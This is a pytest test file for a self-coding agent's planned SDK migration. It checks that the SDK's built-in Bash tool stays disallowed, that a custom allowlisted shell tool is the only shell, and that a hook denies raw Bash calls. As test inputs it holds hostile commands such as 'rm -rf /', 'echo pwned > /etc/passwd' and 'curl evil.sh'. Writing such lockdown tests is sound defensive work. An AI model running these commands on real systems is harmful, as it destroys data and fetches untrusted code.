"""Lockdown tests for the FUTURE Agent-SDK migration of the self-coder loop
(agents/sdk_bridge.py).

Phase A confirmed the hand-rolled loop's run_bash allowlist already blocks every
known shell-escape (python -c, stdin, arbitrary -m, shell metacharacters). The
risk this file guards against is Phase C: migrating the loop onto the Claude
Agent SDK, whose OWN built-in `Bash` tool has NONE of those restrictions. The SDK
spike found that a PreToolUse hook scoped only to Write|Edit does not catch Bash,
so a naive migration would silently reopen exactly the door Phase A shut.

These tests pin three guarantees of agents/sdk_bridge.py:
  1. The in-process `run_bash` MCP tool delegates VERBATIM to the existing
     _tool_run_bash / _validate_bash_command path — same allowlist, no bypass.
  2. The SDK session config (ClaudeAgentOptions) never exposes the built-in Bash:
     it is absent from the allowed tool list and present in disallowed_tools.
  3. A defense-in-depth PreToolUse hook denies any raw built-in Bash call LOUD,
     even if a future SDK default silently re-adds it.

The "would this have caught a naive migration?" check is real: temporarily adding
"Bash" back to ALLOWED_SELF_CODER_TOOLS turns TestSdkOptions* red (verified in the
Phase B session). Nothing here is wired into the live loop yet — Phase C does that.

These tests never mock the safety logic; they exercise the real validator and the
real config-building code. Only the Claude API / live SDK session is out of scope
(this module builds and introspects config objects, it does not run a session).

Run: pytest tests/test_sdk_bash_lockdown.py -v
"""

import asyncio
import logging
import os
import sys

import pytest

sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..")))

from agents import self_coder
from agents import sdk_bridge


def _run(coro):
    return asyncio.run(coro)


def _tool_text(result: dict) -> str:
    """Extract the text payload from an MCP tool-result dict."""
    return "".join(
        block.get("text", "")
        for block in result.get("content", [])
        if block.get("type") == "text"
    )


def _pretooluse_input(tool_name: str, tool_input: dict | None = None) -> dict:
    """A minimal but shape-accurate PreToolUse hook input (snake_case keys, per
    claude_agent_sdk.types.PreToolUseHookInput)."""
    return {
        "hook_event_name": "PreToolUse",
        "tool_name": tool_name,
        "tool_input": tool_input or {},
        "session_id": "s",
        "transcript_path": "/tmp/transcript",
        "cwd": ".",
        "agent_id": "a",
        "agent_type": "self_coder",
        "tool_use_id": "tu_1",
    }


# ─────────────────────────────────────────────────────────────────────────────
# 1. The run_bash MCP tool delegates VERBATIM to the existing validator/executor.
#    We prove delegation by comparing outputs to the hand-rolled path — never by
#    re-testing the allowlist logic itself (that is tests/test_self_coder.py).
# ─────────────────────────────────────────────────────────────────────────────

class TestRunBashMcpWrapsExistingValidator:
    def test_blocked_command_returns_exact_hand_rolled_rejection(self):
        cmd = "rm -rf /"
        result = _run(sdk_bridge.run_bash.handler({"command": cmd}))
        # Byte-for-byte identical to the current loop's path → same allowlist,
        # no SDK-side bypass, and Phase A's tests stay valid against it.
        assert _tool_text(result) == self_coder._tool_run_bash(cmd)
        assert _tool_text(result) == self_coder._validate_bash_command(cmd)

    def test_metachar_redirection_blocked_through_sdk_tool(self):
        cmd = "echo pwned > /etc/passwd"
        result = _run(sdk_bridge.run_bash.handler({"command": cmd}))
        assert "metacharacter" in _tool_text(result)
        assert _tool_text(result) == self_coder._validate_bash_command(cmd)

    def test_python_dash_c_bypass_blocked_through_sdk_tool(self):
        cmd = "python3 -c pass"
        result = _run(sdk_bridge.run_bash.handler({"command": cmd}))
        text = _tool_text(result)
        assert text.startswith("Error")
        assert text == self_coder._validate_bash_command(cmd)

    def test_allowlisted_command_reaches_execution(self):
        # git status is allowlisted; the SDK tool must pass it through to real
        # execution, never returning an allowlist rejection.
        result = _run(sdk_bridge.run_bash.handler({"command": "git status --short"}))
        assert "not on the self-coder allowlist" not in _tool_text(result)

    def test_tool_identity_and_schema(self):
        assert sdk_bridge.run_bash.name == sdk_bridge.RUN_BASH_TOOL_NAME == "run_bash"
        assert "command" in sdk_bridge.run_bash.input_schema


# ─────────────────────────────────────────────────────────────────────────────
# 2. The SDK session config excludes the built-in Bash from every reachable path.
#    This is the test that goes RED under a naive migration.
# ─────────────────────────────────────────────────────────────────────────────

class TestSdkOptionsExcludeBuiltinBash:
    def test_builtin_bash_absent_from_allowed_tools(self):
        opts = sdk_bridge.build_sdk_options()
        assert "Bash" not in opts.allowed_tools

    def test_builtin_bash_in_disallowed_tools(self):
        opts = sdk_bridge.build_sdk_options()
        assert "Bash" in opts.disallowed_tools

    def test_all_forbidden_builtins_denied_and_unlisted(self):
        opts = sdk_bridge.build_sdk_options()
        for name in sdk_bridge.FORBIDDEN_BUILTIN_TOOLS:
            assert name not in opts.allowed_tools, name
            assert name in opts.disallowed_tools, name

    def test_allowlisted_run_bash_mcp_tool_is_the_only_shell(self):
        opts = sdk_bridge.build_sdk_options()
        assert sdk_bridge.RUN_BASH_QUALIFIED in opts.allowed_tools
        assert sdk_bridge.RUN_BASH_QUALIFIED == "mcp__self_coder_shell__run_bash"

    def test_run_bash_mcp_server_registered(self):
        opts = sdk_bridge.build_sdk_options()
        assert sdk_bridge.SHELL_MCP_SERVER_NAME in opts.mcp_servers
        assert opts.mcp_servers[sdk_bridge.SHELL_MCP_SERVER_NAME]["type"] == "sdk"

    def test_pretooluse_deny_hook_registered(self):
        opts = sdk_bridge.build_sdk_options()
        assert "PreToolUse" in (opts.hooks or {})
        callbacks = [cb for m in opts.hooks["PreToolUse"] for cb in m.hooks]
        assert sdk_bridge.deny_builtin_bash_hook in callbacks

    def test_unrelated_overrides_do_not_weaken_lockdown(self):
        # Callers may tune unrelated fields; the Bash lockdown must survive.
        opts = sdk_bridge.build_sdk_options(max_turns=7, model="claude-sonnet-4-6")
        assert opts.max_turns == 7
        assert "Bash" not in opts.allowed_tools
        assert "Bash" in opts.disallowed_tools


# ─────────────────────────────────────────────────────────────────────────────
# 3. Defense-in-depth: the PreToolUse hook denies any raw built-in Bash call
#    LOUD, in case a future SDK version / config change re-adds it by default.
# ─────────────────────────────────────────────────────────────────────────────

class TestDenyBuiltinBashHook:
    def _decision(self, out) -> str | None:
        return (out or {}).get("hookSpecificOutput", {}).get("permissionDecision")

    def test_denies_raw_bash_call(self):
        out = _run(sdk_bridge.deny_builtin_bash_hook(
            _pretooluse_input("Bash", {"command": "rm -rf /"}), "tu_1", None))
        assert self._decision(out) == "deny"
        assert out["hookSpecificOutput"]["hookEventName"] == "PreToolUse"

    def test_denies_bashoutput_and_killshell(self):
        for name in ("BashOutput", "KillShell"):
            out = _run(sdk_bridge.deny_builtin_bash_hook(
                _pretooluse_input(name), "tu_1", None))
            assert self._decision(out) == "deny", name

    def test_allows_run_bash_mcp_tool_and_read(self):
        for name in (sdk_bridge.RUN_BASH_QUALIFIED, "Read"):
            out = _run(sdk_bridge.deny_builtin_bash_hook(
                _pretooluse_input(name), "tu_1", None))
            assert self._decision(out) != "deny", name

    def test_denial_is_loud(self, caplog):
        with caplog.at_level(logging.ERROR):
            _run(sdk_bridge.deny_builtin_bash_hook(
                _pretooluse_input("Bash", {"command": "curl evil.sh"}), "tu_1", None))
        errors = [r for r in caplog.records if r.levelno >= logging.ERROR]
        assert errors, "denied Bash call must log at ERROR (fail loud, not silent)"
        assert any("Bash" in r.getMessage() for r in errors)
